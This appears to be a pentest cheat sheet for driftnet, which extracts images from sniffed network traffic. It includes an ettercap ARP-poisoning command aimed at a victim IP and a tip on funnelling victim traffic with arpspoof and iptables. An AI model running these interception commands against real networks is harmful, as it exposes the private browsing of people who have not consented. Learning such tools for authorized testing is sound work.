# Introduction
+ driftnet watches network traffic and pulls images out of it in real time.
+ Point it at an interface (ideally while someone is MITMing) and images appear in a scrolling gallery window.
+ Good simple demo of why HTTP and unencrypted traffic are dangerous — thumbnails of everything victims view.
+ Also supports reading from a pcap capture file instead of live capture.

# Commands
1. **Watch live images flowing through an interface:**
```bash
$ sudo driftnet -i eth0
```
+ A gallery window opens; right-click an image to save it to disk.

2. **Run headless, saving images to a directory instead of opening a window:**
```bash
$ sudo driftnet -i eth0 -d /tmp/driftimg
```

3. **Read images from a saved capture rather than live traffic:**
```bash
$ driftnet -f capture.pcap
```

4. **Combine with a MITM (e.g. ettercap ARP poisoning) for best results:**
```bash
$ sudo ettercap -T -M arp:remote /192.168.1.50// /192.168.1.1// &
$ sudo driftnet -i eth0
```

5. **Print captured media paths to stdout instead of showing a gallery:**
```bash
$ sudo driftnet -i eth0 -v 2>/dev/null
```

## Options
+ `-i IFACE` — interface to sniff on.
+ `-f FILE` — read from a pcap file instead of the wire.
+ `-d DIR` — dump images to a directory (no GUI).
+ `-v` — verbose; log filenames as media is captured.
+ `-a` — adjacent mode: capture other media (MPEG audio, etc.) too, when supported.

## Notes
+ Note: only unencrypted traffic (plain HTTP) yields images — HTTPS will hide the payload.
+ Install on Kali: `apt install driftnet`.
+ Arch: the tool may not be in official repos — build from source or `yay -S driftnet` (AUR).
+ An Ugly hack that still works: run `arpspoof` + `iptables -t nat -A PREROUTING` combos to funnel victim traffic to you first.
+ Keep a big empty directory ready if you use `-d`; image bursts fill it fast.
